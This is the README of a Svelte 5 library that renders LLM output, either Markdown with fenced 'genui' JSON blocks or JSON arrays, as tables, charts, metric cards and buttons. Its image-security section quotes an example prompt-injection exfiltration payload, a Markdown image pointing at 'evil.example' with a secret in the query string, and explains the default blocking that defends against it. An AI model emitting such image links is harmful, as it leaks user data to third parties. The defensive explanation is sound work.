# svelte-genui

**Theme-agnostic, streaming-ready Generative UI for Svelte 5.**

Turn structured AI outputs—either **hybrid Markdown + fenced ` ```genui ` JSON blocks** or **direct JSON arrays**—into safe, interactive KPIs, searchable/sortable tables, pure SVG charts, tabs, timelines, and actionable buttons without forcing a visual aesthetic on your app.

---

## Features

- **Dual Wire Formats**: Parse natural Markdown interleaved with ```` ```genui ```` blocks (great for conversational agents and fallback clients) *or* render structured `GenUIBlockInput[]` JSON arrays directly from APIs/tool calls.
- **Streaming-Safe & Fault Tolerant**: Unclosed ```` ```genui ```` fences during token streaming render an animated skeleton with the detected component type; common LLM JSON typos (trailing commas, type aliases, numeric strings, tone synonyms) pass through a deterministic `propRepair` normalizer before falling back cleanly.
- **3-Tier Styling That Never Fights Your App**:
  1. **CSS Tokens in `@layer genui`**: Scoped `.genui-root` custom properties (`--genui-surface`, `--genui-accent`, etc.) with ready-made presets (`neutral`, `parchment`, `glass-slate`, `shadcn-bridge`). Host app Tailwind classes and stylesheets always win without `!important`.
  2. **Headless / Class Slots**: Pass `unstyled={true}` + `classes={{ card: '...', table: '...' }}`.
  3. **Registry Overrides**: Swap any built-in block with your own Svelte 5 component via `extendRegistry({ data_table: MyCompanyTable })`.
- **10 High-Value Interactive Blocks**:
  `metric_grid`, `data_table`, `status_list`, `tabs`, `callout`, `chart` (bar, horizontal-bar, line — pure inline SVG), `timeline`, `key_value`, `code_block`, and `action_bar`.
- **Zero Heavy Runtime Dependencies**: Pure lightweight SVG charts, pure XSS-safe Markdown parser, and MIT-licensed Heroicons inline SVG icons.

---

## Quick Start

```svelte
<script lang="ts">
  import { GenUIRenderer, type GenUIActionEvent } from 'svelte-genui';
  import 'svelte-genui/styles';

  let response = $state(`
## System Health Summary

\`\`\`genui
{
  "type": "metric_grid",
  "columns": 3,
  "items": [
    { "label": "CPU Load", "value": "14%", "delta": "-3%", "trend": "down", "tone": "success" },
    { "label": "RAM Used", "value": "1.6 / 4 GB", "tone": "info", "sparkline": [1.4, 1.5, 1.7, 1.6] },
    { "label": "Pending Queue", "value": "2", "tone": "warn" }
  ]
}
\`\`\`
  `);

  function handleAction(ev: GenUIActionEvent) {
    console.log('User triggered:', ev.action, ev.payload);
  }
</script>

<GenUIRenderer
  content={response}
  theme="parchment"
  onAction={handleAction}
/>
```

### Direct JSON Array Mode

```svelte
<GenUIRenderer
  content={[
    { type: 'callout', tone: 'info', title: 'Direct JSON', body: 'Works without Markdown fences.' },
    { type: 'action_bar', actions: [{ label: 'Approve', action: 'approve', variant: 'primary' }] }
  ]}
  theme="glass-slate"
/>
```

---

## Theming Tiers

### Tier 1 — Presets & CSS Tokens
Import `svelte-genui/styles` (or only `svelte-genui/themes/<name>.css`) and pick `theme="neutral" | "parchment" | "glass-slate" | "shadcn"`. Override only the `--genui-*` variables you want:

```css
.my-corporate-chat {
  --genui-surface: #ffffff;
  --genui-accent: #0f766e;       /* interactive buttons, active tabs, links */
  --genui-data: #0284c7;         /* default chart bars/lines & untoned sparklines */
  --genui-data-soft: rgba(2, 132, 199, 0.14);
  --genui-radius: 10px;
}
```

### Pluggable Markdown Renderer & Image Security
Swap the built-in Markdown parser with your own (e.g. `marked` + `DOMPurify`, or a custom Svelte component) via `renderMarkdown` or `markdownComponent` — automatically inherited by top-level prose, `Callout`, and `Tabs`:

```svelte
<GenUIRenderer
  content={msg}
  renderMarkdown={(src) => mySafeMarkedRenderer(src)}
/>
<!-- or pass markdownComponent={MyCustomMarkdownComponent} -->
```

To protect against LLM prompt-injection data exfiltration (`![pixel](https://evil.example/log?secret=...)`), the built-in Markdown renderer **blocks external `<img>` rendering by default** (`allowImages = false`), rendering image alt text cleanly instead. Opt in per renderer/provider only when needed:

```svelte
<!-- Allow trusted hostnames only (or pass true / (url) => boolean) -->
<GenUIRenderer content={msg} allowImages={['cdn.example.com']} />
```

> **Note:** A host on the `allowImages` allow-list still receives whatever query string the model wrote in the URL, so only list hosts you control/run (or pass a predicate function to inspect and reject unexpected query parameters).

### Tier 2 — Unstyled + Slot Classes

```svelte
<GenUIRenderer
  content={msg}
  unstyled={true}
  classes={{ card: 'rounded-lg border p-4 bg-white', button: 'px-3 py-1.5 rounded bg-teal-600 text-white' }}
/>
```

### Tier 3 — Custom Component Registry
Component exports (`MetricGrid`, `DataTable`, `StatusList`, `Tabs`, `Callout`, `Chart`, `Timeline`, `KeyValue`, `Code`, `ActionBar`) sit cleanly alongside core TypeScript interfaces (`MetricGridBlock`, `TabsBlock`, `ChartBlock`, `CodeBlock`, etc.):

```svelte
<script lang="ts">
  import { GenUIRenderer, extendRegistry, type DataTableBlock } from 'svelte-genui';
  import CustomDataTable from './CustomDataTable.svelte';

  const registry = extendRegistry({ data_table: CustomDataTable });
</script>

<GenUIRenderer content={msg} {registry} />
```

---

## Teaching Your AI to Emit `genui`

Use `buildSystemPrompt()` from `@svelte-genui/core` (or copy [docs/hermes-skill.md](docs/hermes-skill.md)):

```ts
import { buildSystemPrompt } from '@svelte-genui/core';

const systemPrompt = buildSystemPrompt({
  blocks: ['metric_grid', 'data_table', 'status_list', 'chart', 'action_bar']
});
```

---

## Playground Studio

```bash
git clone https://github.com/asahfikir/svelte-genui.git
cd svelte-genui
bun install
bun run dev:playground
```

---

## Inspiration & Credits

`svelte-genui` was inspired by **[alexandephilia/momo_genui](https://github.com/alexandephilia/momo_genui)** by **[@alexandephilia](https://github.com/alexandephilia)** — specifically the idea of rendering interactive Generative UI components directly from streaming LLM responses alongside Markdown, pairing strict prompt schemas with forgiving runtime `propRepair`, shipping multi-theme CSS token presets, and testing everything inside an interactive GenUI Studio playground.

Because `momo_genui` is built for React / Next.js, `svelte-genui` brings these concepts natively to **Svelte 5** from scratch with zero theme lock-in (`@layer genui` CSS variables + headless slots + component registry overrides) so any Svelte dashboard or agent UI can adopt it effortlessly.

---

## Attribution & License

- Code: **MIT License** — see [LICENSE](LICENSE).
- Icons: Embedded SVG paths are derived from [Heroicons](https://heroicons.com) (MIT License, Copyright Tailwind Labs, Inc.) — see [NOTICE](NOTICE).
